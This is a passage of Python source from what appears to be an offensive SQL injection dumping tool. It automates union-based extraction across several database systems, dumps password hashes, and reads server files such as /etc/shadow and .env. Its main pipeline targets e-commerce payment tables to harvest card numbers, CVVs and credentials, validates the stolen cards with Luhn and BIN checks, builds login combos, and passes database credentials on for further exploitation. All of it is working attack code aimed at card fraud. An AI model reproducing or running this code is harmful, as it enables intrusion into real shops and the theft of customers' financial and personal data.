                        f"WHERE rn={offset + row_idx + 1}{suffix}"
                    )
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    body, _ = await scanner._fetch(test_url, session)
                    if not body:
                        break
                    match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                    if not match:
                        if row_idx == 0:
                            break
                        break
                    found_any = True
                    raw = match.group(1).strip()
                    if not raw:
                        break
                    values = raw.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                if found_any:
                    break
        
        elif sqli.dbms == "sqlite":
            # SQLite: GROUP_CONCAT or per-row LIMIT/OFFSET
            concat_cols = "||'||'||".join([f"IFNULL({c},'NULL')" for c in columns])
            marker_s = f"slt{random.randint(10000,99999)}"
            marker_e = f"slx{random.randint(10000,99999)}"
            
            for col_idx in sqli.injectable_columns:
                found_any = False
                for row_idx in range(limit):
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = (
                        f"'{marker_s}'||{concat_cols}||'{marker_e}'"
                    )
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM {table}{_nn_sql} LIMIT 1 OFFSET {offset + row_idx}{suffix}"
                    )
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    body, _ = await scanner._fetch(test_url, session)
                    if not body:
                        break
                    match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                    if not match:
                        if row_idx == 0:
                            break
                        break
                    found_any = True
                    raw = match.group(1).strip()
                    if not raw:
                        break
                    values = raw.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                if found_any:
                    break
        
        elif sqli.dbms == "db2":
            # v7.2 M1: IBM DB2 union-based extraction
            concat_cols = "||CHR(124)||CHR(124)||".join(
                [f"COALESCE(CAST({c} AS VARCHAR(512)),'NULL')" for c in columns]
            )
            marker_s = f"db2{random.randint(10000,99999)}"
            marker_e = f"dbx{random.randint(10000,99999)}"
            marker_s_chr = "||".join([f"CHR({ord(ch)})" for ch in marker_s])
            marker_e_chr = "||".join([f"CHR({ord(ch)})" for ch in marker_e])

            for col_idx in sqli.injectable_columns:
                found_any = False
                for row_idx in range(limit):
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = (
                        f"{marker_s_chr}||{concat_cols}||{marker_e_chr}"
                    )
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM {table}{_nn_sql} "
                        f"OFFSET {offset + row_idx} ROWS FETCH FIRST 1 ROWS ONLY{suffix}"
                    )
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    body, _ = await scanner._fetch(test_url, session)
                    if not body:
                        break
                    match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                    if not match:
                        if row_idx == 0:
                            break
                        break
                    found_any = True
                    raw = match.group(1).strip()
                    if not raw:
                        break
                    values = raw.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                if found_any:
                    break

        # Filter injection echo artifacts from extracted rows
        rows = self._filter_echo_rows(rows)
        logger.info(f"Extracted {len(rows)} rows from {table} ({', '.join(columns[:5])}...)")
        return rows

    # SQL injection artifact patterns — if a data value matches these,
    # it's the injection payload echoing back, not real data
    _SQLI_ECHO_PATTERNS = re.compile(
        r'(?:ORDER\s+BY|UNION\s+(?:ALL\s+)?SELECT|GROUP\s+BY|HAVING|'
        r'CONCAT\s*\(|INFORMATION_SCHEMA|IFNULL\s*\(|COALESCE\s*\(|'
        r'CHAR\s*\(\d+\)|0x[0-9a-f]{6,}|LIMIT\s+\d+|OFFSET\s+\d+|'
        r'SELECT\s+.*\s+FROM\s+|INSERT\s+INTO|UPDATE\s+.*\s+SET|'
        r'DELETE\s+FROM|DROP\s+TABLE|AND\s+1\s*=\s*[12]|'
        r'--\s*-|/\*.*\*/)',
        re.IGNORECASE
    )

    @staticmethod
    def _is_injection_echo(value: str) -> bool:
        """Check if a data value is actually an injection payload echo.
        
        v7.2 D8: Tightened — require ≥2 keywords or single keyword at >50% of value
        to avoid false-positive filtering of real data that contains SQL-like words.
        """
        if not value or len(value) < 10:
            return False
        v = value.strip()
        sql_kw_count = len(SQLiDumper._SQLI_ECHO_PATTERNS.findall(v))
        if sql_kw_count >= 3:
            return True
        if sql_kw_count == 2 and len(v) < 200:
            return True
        # Single keyword only if it dominates the value (>50% of chars)
        if sql_kw_count == 1:
            match = SQLiDumper._SQLI_ECHO_PATTERNS.search(v)
            if match and len(match.group()) > len(v) * 0.5:
                return True
        return False

    def _filter_echo_rows(self, rows: List[Dict]) -> List[Dict]:
        """Remove rows that are injection payload echoes."""
        clean = []
        for row in rows:
            has_real_value = False
            row_is_echo = False
            for col, val in row.items():
                if col == '_table':
                    continue
                v = str(val).strip() if val else ''
                if not v or v.lower() in ('null', 'none', ''):
                    continue
                if self._is_injection_echo(v):
                    row_is_echo = True
                    break
                has_real_value = True
            if has_real_value and not row_is_echo:
                clean.append(row)
        if len(rows) != len(clean):
            logger.info(f"Filtered {len(rows)-len(clean)} injection-echo rows "
                       f"(kept {len(clean)}/{len(rows)})")
        return clean

    async def dios_dump(self, sqli: SQLiResult, 
                        session: aiohttp.ClientSession) -> Optional[str]:
        """Perform DIOS (Dump In One Shot) extraction.
        
        Gets complete schema (all tables and columns) in a single query.
        
        Args:
            sqli: SQLi vulnerability result
            session: aiohttp session
            
        Returns:
            Raw DIOS output string, or None
        """
        if sqli.injection_type != "union" or not sqli.injectable_columns:
            return None
        
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        
        null_list = ["NULL"] * sqli.column_count
        
        # Determine injection prefix/suffix using scanner-detected values
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        dios_query = self.DIOS_QUERIES.get(sqli.dbms or "mysql")
        if not dios_query:
            return None
        
        marker_start_str = f"dio{random.randint(10000, 99999)}"
        marker_end_str = f"dix{random.randint(10000, 99999)}"
        marker_start_hex = marker_start_str.encode().hex()
        marker_end_hex = marker_end_str.encode().hex()
        
        for col_idx in sqli.injectable_columns:
            null_list_copy = null_list.copy()
            # Use DBMS-appropriate marker wrapping
            null_list_copy[col_idx] = self._dbms_marker_wrap(
                sqli.dbms, marker_start_hex, marker_end_hex,
                marker_start_str, marker_end_str, dios_query
            )
            
            query = f"{prefix}UNION ALL SELECT {','.join(null_list_copy)}{suffix}"
            test_params = params.copy()
            test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
            test_url = scanner._build_url(base, test_params)
            
            body, _ = await scanner._fetch(test_url, session)
            if body:
                match = re.search(rf'{re.escape(marker_start_str)}(.+?){re.escape(marker_end_str)}', body, re.S)
                if match:
                    raw = match.group(1)
                    logger.info(f"DIOS dump successful, {len(raw)} chars extracted")
                    return raw
        
        return None

    # ═══════════════════════════════════════════════════════════════
    #  Advanced Extraction: File Read, Privileges, System Tables
    # ═══════════════════════════════════════════════════════════════

    FILE_READ_QUERIES = {
        "mysql": "LOAD_FILE('{filepath}')",
        "mssql": (
            "STUFF((SELECT CAST(BulkColumn AS VARCHAR(MAX)) "
            "FROM OPENROWSET(BULK '{filepath}', SINGLE_CLOB) AS x "
            "FOR XML PATH('')),1,0,'')"
        ),
        "postgresql": "pg_read_file('{filepath}')",
    }

    PRIVILEGE_QUERIES = {
        "mysql": {
            "is_dba": "(SELECT IF(CURRENT_USER LIKE '%root%' OR (SELECT super_priv FROM mysql.user WHERE user=SUBSTRING_INDEX(CURRENT_USER,'@',1) LIMIT 1)='Y','DBA','NOT_DBA'))",
            "current_user": "CURRENT_USER()",
            "hostname": "@@hostname",
            "datadir": "@@datadir",
            "version": "@@version",
            "all_dbs": "(SELECT GROUP_CONCAT(schema_name SEPARATOR ',') FROM information_schema.schemata)",
        },
        "mssql": {
            "is_dba": "(SELECT CASE WHEN IS_SRVROLEMEMBER('sysadmin')=1 THEN 'DBA' ELSE 'NOT_DBA' END)",
            "current_user": "SYSTEM_USER",
            "hostname": "@@SERVERNAME",
            "version": "@@VERSION",
            "all_dbs": "STUFF((SELECT ','+name FROM master..sysdatabases FOR XML PATH('')),1,1,'')",
        },
        "postgresql": {
            "is_dba": "(SELECT CASE WHEN (SELECT usesuper FROM pg_user WHERE usename=current_user) THEN 'DBA' ELSE 'NOT_DBA' END)",
            "current_user": "current_user",
            "hostname": "inet_server_addr()::text",
            "version": "version()",
            "all_dbs": "(SELECT string_agg(datname,',') FROM pg_database WHERE datistemplate=false)",
        },
        "oracle": {
            "is_dba": "(SELECT CASE WHEN (SELECT GRANTED_ROLE FROM DBA_ROLE_PRIVS WHERE GRANTEE=USER AND GRANTED_ROLE='DBA') IS NOT NULL THEN 'DBA' ELSE 'NOT_DBA' END FROM dual)",
            "current_user": "USER",
            "hostname": "(SELECT UTL_INADDR.GET_HOST_NAME FROM dual)",
            "version": "(SELECT banner FROM v$version WHERE ROWNUM=1)",
            "all_dbs": "(SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users)",
        },
    }

    SYSTEM_TABLE_QUERIES = {
        "mysql": {
            "password_hashes": (
                "(SELECT GROUP_CONCAT(user,0x3a,authentication_string SEPARATOR 0x3c62723e) "
                "FROM mysql.user)"
            ),
        },
        "mssql": {
            "password_hashes": (
                "STUFF((SELECT CHAR(60)+CHAR(98)+CHAR(114)+CHAR(62)+name+CHAR(58)+"
                "CONVERT(VARCHAR(MAX),password_hash,1) FROM master.sys.sql_logins "
                "FOR XML PATH('')),1,0,'')"
            ),
            "linked_servers": (
                "STUFF((SELECT CHAR(60)+CHAR(98)+CHAR(114)+CHAR(62)+srvname "
                "FROM master..sysservers FOR XML PATH('')),1,0,'')"
            ),
        },
        "postgresql": {
            "password_hashes": (
                "(SELECT string_agg(usename||':'||COALESCE(passwd,'no_pass'),chr(10)) "
                "FROM pg_shadow)"
            ),
        },
    }

    async def check_privileges(self, sqli: SQLiResult,
                                session: aiohttp.ClientSession) -> Dict[str, str]:
        """Check DBA privileges and gather server info.
        
        Returns dict with keys: is_dba, current_user, hostname, version, all_dbs, datadir.
        """
        if sqli.injection_type != "union" or not sqli.injectable_columns:
            return {}
        
        dbms = sqli.dbms or "mysql"
        priv_queries = self.PRIVILEGE_QUERIES.get(dbms, {})
        if not priv_queries:
            return {}
        
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        null_list = ["NULL"] * sqli.column_count
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        results = {}
        for key, query_expr in priv_queries.items():
            marker_s = f"prv{random.randint(10000, 99999)}"
            marker_e = f"pre{random.randint(10000, 99999)}"
            marker_s_hex = marker_s.encode().hex()
            marker_e_hex = marker_e.encode().hex()
            
            for col_idx in sqli.injectable_columns[:1]:
                nl = null_list.copy()
                nl[col_idx] = self._dbms_marker_wrap(
                    dbms, marker_s_hex, marker_e_hex, marker_s, marker_e, query_expr
                )
                
                q = f"{prefix}UNION ALL SELECT {','.join(nl)}{suffix}"
                test_params = params.copy()
                test_params[sqli.parameter] = [self._inject_value(original, q, is_replace)]
                test_url = scanner._build_url(base, test_params)
                
                body, _ = await scanner._fetch(test_url, session)
                if body:
                    match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                    if match:
                        results[key] = match.group(1).strip()
                        break
        
        if results:
            logger.info(f"Privilege check: {results}")
        return results

    async def read_file(self, sqli: SQLiResult, filepath: str,
                         session: aiohttp.ClientSession) -> Optional[str]:
        """Read a file from the server via SQL injection.
        
        Uses LOAD_FILE (MySQL), OPENROWSET (MSSQL), or pg_read_file (PostgreSQL).
        """
        if sqli.injection_type != "union" or not sqli.injectable_columns:
            return None
        
        dbms = sqli.dbms or "mysql"
        file_query_tpl = self.FILE_READ_QUERIES.get(dbms)
        if not file_query_tpl:
            return None
        
        file_query = file_query_tpl.format(filepath=filepath)
        
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        null_list = ["NULL"] * sqli.column_count
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        marker_s = f"frd{random.randint(10000, 99999)}"
        marker_e = f"fre{random.randint(10000, 99999)}"
        marker_s_hex = marker_s.encode().hex()
        marker_e_hex = marker_e.encode().hex()
        
        for col_idx in sqli.injectable_columns[:1]:
            nl = null_list.copy()
            nl[col_idx] = self._dbms_marker_wrap(
                dbms, marker_s_hex, marker_e_hex, marker_s, marker_e, file_query
            )
            
            q = f"{prefix}UNION ALL SELECT {','.join(nl)}{suffix}"
            test_params = params.copy()
            test_params[sqli.parameter] = [self._inject_value(original, q, is_replace)]
            test_url = scanner._build_url(base, test_params)
            
            body, _ = await scanner._fetch(test_url, session)
            if body:
                match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                if match:
                    content = match.group(1)
                    logger.info(f"File read successful: {filepath} ({len(content)} chars)")
                    return content
        
        return None

    async def dump_password_hashes(self, sqli: SQLiResult,
                                    session: aiohttp.ClientSession) -> Optional[str]:
        """Extract DBMS user password hashes from system tables.
        
        MySQL: mysql.user, MSSQL: master.sys.sql_logins, PostgreSQL: pg_shadow.
        """
        if sqli.injection_type != "union" or not sqli.injectable_columns:
            return None
        
        dbms = sqli.dbms or "mysql"
        sys_queries = self.SYSTEM_TABLE_QUERIES.get(dbms, {})
        hash_query = sys_queries.get("password_hashes")
        if not hash_query:
            return None
        
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        null_list = ["NULL"] * sqli.column_count
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        marker_s = f"hsh{random.randint(10000, 99999)}"
        marker_e = f"hse{random.randint(10000, 99999)}"
        marker_s_hex = marker_s.encode().hex()
        marker_e_hex = marker_e.encode().hex()
        
        for col_idx in sqli.injectable_columns[:1]:
            nl = null_list.copy()
            nl[col_idx] = self._dbms_marker_wrap(
                dbms, marker_s_hex, marker_e_hex, marker_s, marker_e, hash_query
            )
            
            q = f"{prefix}UNION ALL SELECT {','.join(nl)}{suffix}"
            test_params = params.copy()
            test_params[sqli.parameter] = [self._inject_value(original, q, is_replace)]
            test_url = scanner._build_url(base, test_params)
            
            body, _ = await scanner._fetch(test_url, session)
            if body:
                match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                if match:
                    hashes = match.group(1)
                    logger.info(f"Password hashes extracted ({len(hashes)} chars)")
                    return hashes
        
        return None

    async def enumerate_databases(self, sqli: SQLiResult,
                                   session: aiohttp.ClientSession) -> List[str]:
        """Enumerate all accessible databases (not just current).
        
        Returns list of database names.
        """
        if sqli.injection_type != "union" or not sqli.injectable_columns:
            return []
        
        dbms = sqli.dbms or "mysql"
        priv_queries = self.PRIVILEGE_QUERIES.get(dbms, {})
        db_query = priv_queries.get("all_dbs")
        if not db_query:
            return []
        
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        null_list = ["NULL"] * sqli.column_count
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        marker_s = f"dbe{random.randint(10000, 99999)}"
        marker_e = f"dbn{random.randint(10000, 99999)}"
        marker_s_hex = marker_s.encode().hex()
        marker_e_hex = marker_e.encode().hex()
        
        for col_idx in sqli.injectable_columns[:1]:
            nl = null_list.copy()
            nl[col_idx] = self._dbms_marker_wrap(
                dbms, marker_s_hex, marker_e_hex, marker_s, marker_e, db_query
            )
            
            q = f"{prefix}UNION ALL SELECT {','.join(nl)}{suffix}"
            test_params = params.copy()
            test_params[sqli.parameter] = [self._inject_value(original, q, is_replace)]
            test_url = scanner._build_url(base, test_params)
            
            body, _ = await scanner._fetch(test_url, session)
            if body:
                match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                if match:
                    raw = match.group(1).strip()
                    dbs = [d.strip() for d in raw.split(",") if d.strip()]
                    logger.info(f"Enumerated {len(dbs)} databases: {dbs}")
                    return dbs
        
        return []

    # ═══════════════════════════════════════════════════════════════
    #  Common server files to attempt reading
    # ═══════════════════════════════════════════════════════════════
    INTERESTING_FILES = {
        "linux": [
            "/etc/passwd",
            "/etc/shadow",
            "/etc/hosts",
            "/proc/self/environ",
            "/var/www/html/wp-config.php",
            "/var/www/html/configuration.php",
            "/var/www/html/.env",
            "/var/www/html/config.php",
            "/var/www/html/config/database.php",
            "/var/www/html/app/etc/local.xml",
            "/home/www/.env",
        ],
        "windows": [
            "C:\\Windows\\System32\\drivers\\etc\\hosts",
            "C:\\inetpub\\wwwroot\\web.config",
            "C:\\inetpub\\wwwroot\\appsettings.json",
        ],
    }

    async def auto_file_read(self, sqli: SQLiResult,
                              session: aiohttp.ClientSession) -> Dict[str, str]:
        """Attempt to read common interesting files from the server.
        
        Returns dict of {filepath: content} for successfully read files.
        """
        results = {}
        
        # Try Linux files first (most common web servers)
        for filepath in self.INTERESTING_FILES["linux"]:
            content = await self.read_file(sqli, filepath, session)
            if content and len(content) > 5:
                results[filepath] = content
                logger.info(f"Read {filepath}: {len(content)} chars")
                if len(results) >= 5:
                    break
            await asyncio.sleep(0.3)
        
        # Try Windows files if Linux ones failed
        if not results:
            for filepath in self.INTERESTING_FILES["windows"]:
                content = await self.read_file(sqli, filepath, session)
                if content and len(content) > 5:
                    results[filepath] = content
                    logger.info(f"Read {filepath}: {len(content)} chars")
                    if len(results) >= 3:
                        break
                await asyncio.sleep(0.3)
        
        return results

    async def targeted_dump(self, sqli: SQLiResult,
                            session: aiohttp.ClientSession,
                            platform_hint: Optional[str] = None) -> DumpedData:
        """Perform targeted data extraction focusing on high-value tables.
        
        Pipeline:
        1. Enumerate all tables
        2. Filter to high-value targets (cards, users, payments, config)
        3. Enumerate columns for target tables
        4. Extract data from columns matching whitelist
        5. Categorize extracted data
        
        Args:
            sqli: SQLi vulnerability result
            session: aiohttp session
            
        Returns:
            DumpedData with categorized findings
        """
        dump = DumpedData(
            url=sqli.url,
            dbms=sqli.dbms or "unknown",
            database=sqli.current_db or "",
        )
        
        # v7.0 Step 4: Set WAF evasion for this dump session
        self._waf_evasion = getattr(sqli, 'waf_evasion', '') or ''
        
        import time as _time
        _dump_start = _time.monotonic()
        _DUMP_MAX_SECS = 300  # Internal dump budget — 5 minutes for thorough card/payment extraction
        
        # Step 1: Enumerate tables
        all_tables = await self.enumerate_tables(sqli, session)
        if not all_tables:
            logger.warning(f"No tables found for {sqli.url}")
            return dump
        
        # Step 2: Prefer card/payment/gateway tables, but fall back to ALL tables
        # v7.1: Fixed — previously returned empty DumpedData when no tables matched
        # TARGET_TABLES patterns, causing zero dumps on real-world targets with custom names
        target_tables = [t for t in all_tables if self._is_target_table(t)]
        if not target_tables:
            # No card/payment tables found — fall back to dumping ALL tables (capped)
            logger.warning(f"No card/payment tables matched from {len(all_tables)} tables: "
                          f"{all_tables[:20]} — falling back to general dump")
            dump.raw_dumps.append(f"=== ALL TABLES (no card/payment match — general dump) ===\n{','.join(all_tables)}")
            # Prioritize tables with common data names (users, accounts, customers, orders, etc.)
            _data_hints = {"user", "account", "customer", "member", "order", "admin",
                          "login", "session", "profile", "employee", "config", "setting",
                          "credential", "auth", "token", "person", "contact", "client"}
            prioritized = sorted(all_tables, key=lambda t: (
                0 if any(h in t.lower() for h in _data_hints) else 1, t
            ))
            target_tables = prioritized[:10]  # Cap at 10 for general dumps
            logger.info(f"General dump: selected {len(target_tables)} tables: {target_tables}")
        else:
            # v10: Platform hint — boost platform-specific tables to front
            if platform_hint:
                _platform_lower = platform_hint.lower().replace(" ", "")
                _PLATFORM_CATEGORY_MAP = {
                    "woocommerce": "woo_payments", "wordpress": "woo_payments",
                    "magento": "magento_payments", "adobe_commerce": "magento_payments",
                    "prestashop": "prestashop", "opencart": "opencart",
                    "whmcs": "whmcs", "oscommerce": "oscommerce",
                    "spree": "spree", "solidus": "spree",
                    "cscart": "cscart", "cs-cart": "cscart",
                    "drupal": "drupal_commerce", "ubercart": "drupal_commerce",
                    "zencart": "zencart", "zen_cart": "zencart",
                    "nopcommerce": "nopcommerce",
                    "xcart": "xcart", "x-cart": "xcart",
                    "saleor": "saleor", "medusa": "medusa",
                    "bagisto": "bagisto", "shopware": "shopware",
                    "virtuemart": "virtuemart", "ecwid": "ecwid",
                }
                _cat = _PLATFORM_CATEGORY_MAP.get(_platform_lower, "")
                if _cat and _cat in self.TARGET_TABLES:
                    _platform_names = set(self.TARGET_TABLES[_cat])
                    target_tables.sort(key=lambda t: (
                        0 if t.lower() in _platform_names or
                        any(pn in t.lower() for pn in _platform_names if '_' in pn)
                        else 1
                    ))
                    logger.info(f"[Platform] Boosted {_cat} tables for {platform_hint}")
            # Cap at 8 high-value tables to stay within timeout
            # v11: Cap raised from 8 to 15 — e-commerce DBs often have 10-15 payment tables
            if len(target_tables) > 15:
                logger.info(f"Found {len(target_tables)} high-value tables, capping at 15: {target_tables[:15]}")
                target_tables = target_tables[:15]
            else:
                logger.info(f"Found {len(target_tables)} high-value tables: {target_tables}")
        
        # Step 3+4: Enumerate columns and extract data for each target table
        for table in target_tables:
            # Check dump budget
            if _time.monotonic() - _dump_start > _DUMP_MAX_SECS:
                logger.info(f"Dump time budget ({_DUMP_MAX_SECS}s) reached after "
                           f"{len(dump.data)} tables extracted — skipping remaining")
                break
            
            columns = await self.enumerate_columns(sqli, table, session)
            if not columns:
                continue
            
            dump.tables[table] = columns
            
            # Determine if this is a core card/payment table that should get ALL columns extracted
            _card_payment_keywords = (
                "card", "cc", "credit", "payment", "billing", "checkout",
                "transaction", "order", "invoice", "purchase", "charge",
                "subscription", "stripe", "paypal", "braintree",
            )
            table_lower = table.lower()
            is_card_payment_table = any(kw in table_lower for kw in _card_payment_keywords)
            
            # Filter to high-value columns — but for card/payment tables, extract ALL
            target_cols = []
            for col in columns:
                if self._is_target_column(col):
                    target_cols.append(col)
            
            if is_card_payment_table:
                # Card/payment tables: extract ALL columns — the whole row matters
                # (card number, holder name, expiry, CVV, billing address, etc.)
                extract_cols = columns
                if target_cols:
                    logger.info(f"Card/payment table '{table}': extracting ALL "
                               f"{len(columns)} columns ({len(target_cols)} matched whitelist)")
                else:
                    logger.info(f"Card/payment table '{table}': extracting ALL "
                               f"{len(columns)} columns (0 matched whitelist, trusting table name)")
            elif target_cols:
                # Non-card table but has target columns — extract just those
                extract_cols = target_cols
            else:
                # No card table, no target columns — check if it's a credential table
                _cred_keywords = ("user", "member", "admin", "customer", "client",
                                  "account", "login", "subscriber", "profile")
                is_cred_table = any(kw in table_lower for kw in _cred_keywords)
                if is_cred_table:
                    # Extract all columns from credential tables for combo generation
                    extract_cols = columns[:15]  # Cap at 15 cols to avoid excessive data
                    logger.info(f"Credential table '{table}': extracting {len(extract_cols)} "
                               f"columns for combo generation")
                else:
                    logger.info(f"Skipping table '{table}' — no card/payment/key columns "
                               f"among {len(columns)} cols: {columns[:8]}")
                    continue
            
            # Extract data
            rows = await self.extract_data(sqli, table, extract_cols, session)
            if rows:
                # v3.2: Luhn early-check — if table looks like a card table but
                # first 3 rows have zero Luhn-valid numbers, skip the rest
                is_card_table = any(
                    kw in table.lower()
                    for kw in ("card", "cc", "credit", "payment_card", "billing_card")
                )
                # v12: Only skip on Luhn fail for strict card-name tables, check 10 rows
                _strict_card_kw = ("card", "cc", "credit_card", "creditcard", "card_number")
                _is_strict_card = any(kw in table.lower() for kw in _strict_card_kw)
                if is_card_table and not _is_strict_card and HAS_ADVANCED and not early_card_check(rows, min_rows=10):
                    logger.info(f"[Luhn] Table '{table}' has no Luhn-valid cards in first "
                               f"{min(10, len(rows))} rows — skipping as false-positive")
                    continue

                dump.data[table] = rows
                
                # Categorize each row — with v3.2 Luhn + BIN validation
                for row in rows:
                    categorized = self._categorize_row(row)
                    # v3.2: Filter card_data through Luhn + real-card check
                    if HAS_ADVANCED:
                        for card_entry in categorized["card_data"]:
                            card_num = ""
                            for v in card_entry.values():
                                import re as _re
                                s = _re.sub(r'[\s\-]', '', str(v))
                                if _re.match(r'^[1-9]\d{12,18}$', s):
                                    card_num = s
                                    break
                            if card_num:
                                is_valid, network, reason = is_real_card(card_num)
                                if is_valid:
                                    card_entry["_network"] = network
                                    card_entry["_luhn_valid"] = True
                                    dump.card_data.append(card_entry)
                                else:
                                    logger.debug(f"[BIN] Rejected card {card_num[:6]}...: {reason}")
                            else:
                                # v9.5: Skip entries with no parseable card number
                                logger.debug(f"[BIN] Skipping card entry with no parseable number: {list(card_entry.keys())}")
                    else:
                        dump.card_data.extend(categorized["card_data"])
                    dump.credentials.extend(categorized["credentials"])
                    dump.gateway_keys.extend(categorized["gateway_keys"])
            
            # Small delay between tables
            await asyncio.sleep(0.5)
        
        # Step 5: Try DIOS dump as backup (skip if running low on time)
        dios_raw = None
        _elapsed = _time.monotonic() - _dump_start
        if _elapsed < _DUMP_MAX_SECS - 15:
            dios_raw = await self.dios_dump(sqli, session)
        else:
            logger.info(f"Time budget {_elapsed:.0f}s/{_DUMP_MAX_SECS}s — skipping DIOS dump")
        if dios_raw:
            dump.raw_dumps.append(dios_raw)
            
            # Parse DIOS output for table::column pairs
            for match in re.finditer(r'<br>(\w+)::(\w+)', dios_raw):
                table, column = match.group(1), match.group(2)
                if table not in dump.tables:
                    dump.tables[table] = []
                if column not in dump.tables[table]:
                    dump.tables[table].append(column)
            
            # v12: Scan DIOS raw output for incidental card data
            self._scan_body_for_cards(dios_raw)
        
        # Step 6: Advanced extraction — privileges, databases, hashes, file reads
        _elapsed = _time.monotonic() - _dump_start
        if _elapsed >= _DUMP_MAX_SECS - 10:
            logger.info(f"Time budget {_elapsed:.0f}s/{_DUMP_MAX_SECS}s — skipping advanced extraction")
        else:
            try:
                privs = await self.check_privileges(sqli, session)
                if privs:
                    dump.raw_dumps.append(f"=== PRIVILEGES ===\n{json.dumps(privs, indent=2)}")
                    
                    # If DBA, try to get password hashes
                    if privs.get("is_dba") == "DBA":
                        hashes = await self.dump_password_hashes(sqli, session)
                        if hashes:
                            dump.raw_dumps.append(f"=== DB PASSWORD HASHES ===\n{hashes}")
                    
                    # Enumerate all databases
                    all_dbs = await self.enumerate_databases(sqli, session)
                    if all_dbs:
                        dump.raw_dumps.append(f"=== ALL DATABASES ===\n{','.join(all_dbs)}")
                        
                        # v3.2: Cross-database pivoting — scan ALL databases for card tables
                        if HAS_ADVANCED and len(all_dbs) > 1:
                            _elapsed2 = _time.monotonic() - _dump_start
                            pivot_budget = max(30, _DUMP_MAX_SECS - _elapsed2 - 10)
                            try:
                                pivot_findings = await CrossDatabasePivoter.pivot_all_databases(
                                    sqli, self, all_dbs, session,
                                    max_databases=8,
                                    time_budget=pivot_budget,
                                )
                                if pivot_findings:
                                    dump.raw_dumps.append(
                                        f"=== CROSS-DB PIVOT ===\n"
                                        f"{json.dumps(pivot_findings, indent=2)}"
                                    )
                                    # Extract from high-value tables found in other databases
                                    for pf in pivot_findings[:3]:
                                        for hv_table in pf.get("high_value_tables", [])[:2]:
                                            logger.info(f"[CrossDB] Extracting from "
                                                       f"{pf['database']}.{hv_table}")
                            except Exception as e:
                                logger.debug(f"Cross-DB pivot error: {e}")
                
                # Try to read server files (only if DBA or MySQL with FILE priv)
                file_reads = {}
                if privs and (privs.get("is_dba") == "DBA" or sqli.dbms == "mysql"):
                    file_reads = await self.auto_file_read(sqli, session)
                    if file_reads:
                        for fpath, content in file_reads.items():
                            dump.raw_dumps.append(f"=== FILE: {fpath} ===\n{content[:5000]}")
                    
                    # v3.2: Parse config files for DB credentials
                    if HAS_ADVANCED:
                        try:
                            config_creds = await ConfigCredentialParser.extract_and_parse_configs(
                                sqli, self, session,
                                existing_file_reads=file_reads,
                            )
                            if config_creds:
                                dump.raw_dumps.append(
                                    f"=== CONFIG CREDENTIALS (v3.2) ===\n"
                                    f"{json.dumps(config_creds, indent=2, default=str)}"
                                )
                                # Store credentials for port_exploiter handoff
                                for cred in config_creds:
                                    dump.gateway_keys.append({
                                        "type": "db_credential",
                                        "db_user": cred.get("db_user", ""),
                                        "db_pass": cred.get("db_pass", ""),
                                        "db_host": cred.get("db_host", ""),
                                        "db_name": cred.get("db_name", ""),
                                        "source_file": cred.get("source_file", ""),
                                    })
                                    logger.info(f"[ConfigCreds] DB cred: "
                                               f"{cred.get('db_user')}@{cred.get('db_host')}")
                        except Exception as e:
                            logger.debug(f"Config credential parsing error: {e}")
            except Exception as e:
                logger.debug(f"Advanced extraction error: {e}")
        
        # v12: Merge incidental cards found in error/response bodies
        if self._incidental_cards:
            dump.card_data.extend(self._incidental_cards)
            logger.info(f"[CardScan] Merged {len(self._incidental_cards)} incidental cards from response bodies")
            self._incidental_cards = []
            self._incidental_seen = set()
        
        logger.info(f"Targeted dump complete for {sqli.url}: "
                    f"{len(dump.card_data)} card entries, "
                    f"{len(dump.credentials)} credentials, "
                    f"{len(dump.gateway_keys)} gateway keys, "
                    f"{dump.total_rows} total rows")
        
        return dump

